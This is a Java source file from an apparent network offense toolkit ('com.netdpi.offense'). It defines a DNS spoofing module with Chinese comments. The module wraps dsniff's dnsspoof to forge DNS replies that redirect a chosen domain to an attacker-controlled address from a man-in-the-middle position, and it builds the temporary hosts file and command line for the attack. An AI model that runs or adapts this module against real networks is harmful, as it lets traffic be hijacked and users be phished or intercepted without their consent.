package com.netdpi.offense;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;

/** DNS 应答伪造：把指定域名指向受控地址（配合中间人位置使用）。 */
final class DnsSpoofModule extends ProcessModule {

    private volatile Path hostsFile;

    @Override
    public String id() {
        return "dns-spoof";
    }

    @Override
    public String name() {
        return "DNS 应答伪造（投毒）";
    }

    @Override
    public String risk() {
        return "high";
    }

    @Override
    public String requires() {
        return "管理员权限 + 中间人位置 + dnsspoof（dsniff 套件）";
    }

    @Override
    protected List<String> toolCandidates() {
        return List.of("/usr/sbin/dnsspoof", "/usr/bin/dnsspoof", "/opt/homebrew/bin/dnsspoof");
    }

    @Override
    protected List<List<String>> commands(Map<String, String> args) throws IOException {
        String t = tool();
        if (t == null) throw new IOException("未找到 dnsspoof（可用 -Dnetdpi.tool.dns-spoof 指定路径）");
        String domain = args.getOrDefault("domain", "example.test");
        String ip = args.getOrDefault("ip", "10.0.0.1");
        String iface = args.getOrDefault("iface", "any");
        String file = args.get("hosts");
        if (file == null || file.isBlank()) {
            hostsFile = Files.createTempFile("netdpi-dnsspoof-", ".hosts");
            Files.writeString(hostsFile, ip + " " + domain + "\n", StandardCharsets.UTF_8);
            file = hostsFile.toString();
        }
        List<String> cmd = new ArrayList<>();
        cmd.add(t);
        cmd.add("-i");
        cmd.add(iface);
        cmd.add("-f");
        cmd.add(file);
        return List.of(cmd);
    }

    @Override
    public java.util.Map<String, Object> stop() {
        java.util.Map<String, Object> res = super.stop();
        if (hostsFile != null) {
            try {
                java.nio.file.Files.deleteIfExists(hostsFile);
            } catch (java.io.IOException ignore) {
                // 删不掉就留着，不影响停止
            }
            hostsFile = null;
        }
        return res;
    }

    @Override
    public List<String> plan(Map<String, String> args) {
        List<String> out = super.plan(args);
        out.add("# 记录将写入临时 hosts 文件（示例：" + args.getOrDefault("ip", "10.0.0.1") + " "
                + args.getOrDefault("domain", "example.test") + "）");
        return out;
    }
}
